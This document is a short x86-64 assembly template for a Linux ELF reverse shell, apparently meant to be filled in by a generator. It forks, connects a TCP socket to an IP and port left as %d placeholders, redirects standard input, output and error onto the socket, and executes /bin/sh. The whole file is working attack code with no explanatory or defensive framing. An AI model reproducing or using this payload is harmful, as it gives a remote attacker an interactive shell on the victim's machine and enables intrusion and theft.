format ELF64 



AF_INET equ 2
SOCK_STREAM equ 1
INADDR_ANY equ 0



mov rax, 0x39
syscall ; Fork

cmp rax, 0
jnz Quit


mov rbp, rsp
sub rsp, 8 + 16 + 8  ; Socket desc + Sockaddr_in + /bin/sh


mov rax, 0x29
mov rdi, AF_INET
mov rsi, SOCK_STREAM
mov rdx, 0
syscall ; Socket

cmp rax, 0
jl Quit


mov qword [rbp-8], rax
mov word [rbp-8-16], AF_INET
mov dword [rbp-8-16+4], %d
mov word [rbp-8-16+2], %d 


mov rax, 0x2A
mov rdi, [rbp-8]
lea rsi, [rbp-8-16]
mov rdx, 16
syscall ; Connect

cmp rax, 0
jl Quit



mov rax, 0x21
mov rdi, [rbp-8]
mov rsi, 0
syscall ; Dup2

mov rax, 0x21
inc rsi
syscall

mov rax, 0x21
inc rsi
syscall



mov byte [rbp-8-16-8], '/'
mov byte [rbp-8-16-7], 'b'
mov byte [rbp-8-16-6], 'i'
mov byte [rbp-8-16-5], 'n'
mov byte [rbp-8-16-4], '/'
mov byte [rbp-8-16-3], 's'
mov byte [rbp-8-16-2], 'h'
mov byte [rbp-8-16-1], 0


lea rcx, [rbp-8-16-8]
push 0
push rcx

mov rax, 0x3B
mov rdi, rcx
mov rsi, rsp
mov rdx, 0
syscall ; Execve

Quit:
mov rax, 0x3C
xor rdi, rdi
syscall ; Exit


